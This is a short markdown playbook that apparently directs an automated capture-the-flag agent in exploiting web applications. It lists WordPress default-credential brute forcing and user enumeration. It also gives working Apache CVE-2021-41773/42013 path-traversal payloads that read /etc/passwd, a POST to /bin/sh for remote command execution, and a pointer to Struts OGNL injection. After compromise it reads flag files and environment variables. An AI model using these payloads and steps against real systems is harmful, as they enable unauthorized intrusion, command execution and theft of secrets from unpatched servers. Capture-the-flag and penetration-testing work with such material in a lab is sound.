# Attack Guide: CVE Exploitation
Tags: cve, known vulnerability, exploit, wordpress, apache, struts

## Strategy
1. GET / to identify the application, framework, and version (check page_text, html_comments, response headers).
2. Look for common identifiers:
   - WordPress: /wp-login.php, /wp-admin/, meta generator tag
   - Apache: Server header, /server-status, /server-info
   - Struts: .action or .do URLs, OGNL errors
   - Node.js: X-Powered-By: Express
   - PHP: X-Powered-By: PHP/x.x

## WordPress CVEs
1. GET /wp-login.php — try admin:admin, admin:password via brute_force.
2. GET /wp-json/wp/v2/users — enumerate users.
3. Check for vulnerable plugins: GET /wp-content/plugins/ — list installed plugins.
4. Common plugin vulns:
   - File manager plugins: direct file upload/access
   - Form/contact plugins: SQL injection or file upload
   - Backup plugins: download backup files
5. After RCE: cat /flag.txt, cat /FLAG.txt, cat /opt/flag.txt, cat /tmp/flag

## Apache CVEs
- Apache 2.4.49/2.4.50 (CVE-2021-41773/42013): Path traversal via URL encoding
  GET /cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd
  GET /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd
  For RCE with mod_cgi: POST /cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh with raw_body="echo;cat /flag.txt"
- Apache Struts OGNL injection: inject via Content-Type or other headers

## General CVE Approach
1. Identify exact version numbers from headers, pages, error messages.
2. Try known exploit paths for that version.
3. Flag locations: /flag.txt, /FLAG.txt, /tmp/flag, /opt/flag.txt, /root/flag.txt
4. Run `env` or `printenv` after getting RCE — flag may be in environment variable.
